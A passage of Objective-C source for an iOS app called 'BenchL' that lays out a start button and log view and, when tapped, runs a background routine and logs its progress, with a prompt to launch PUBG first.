        [_startButton.heightAnchor constraintEqualToConstant:52],

        [_logView.topAnchor constraintEqualToAnchor:_startButton.bottomAnchor constant:14],
        [_logView.leadingAnchor constraintEqualToAnchor:safe.leadingAnchor constant:20],
        [_logView.trailingAnchor constraintEqualToAnchor:safe.trailingAnchor constant:-20],
        [_logView.bottomAnchor constraintEqualToAnchor:safe.bottomAnchor constant:-12],
    ]];

    benchl_log(@"BenchL ready. Launch PUBG, then Start.");
}

- (void)startTapped {
    if (_busy) return;
    _busy = YES;
    _statusLabel.text = @"running...";
    _startButton.enabled = NO;
    log_session_begin();
    NSString *logPath = log_most_recent_session_path();
    benchl_log(@"log file: %@", logPath ?: @"(unavailable)");
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        benchl_flow();
        dispatch_async(dispatch_get_main_queue(), ^{
            self->_busy = NO;
            self->_startButton.enabled = YES;
            self->_statusLabel.text = @"done (see log)";
        });
    });
}
@end
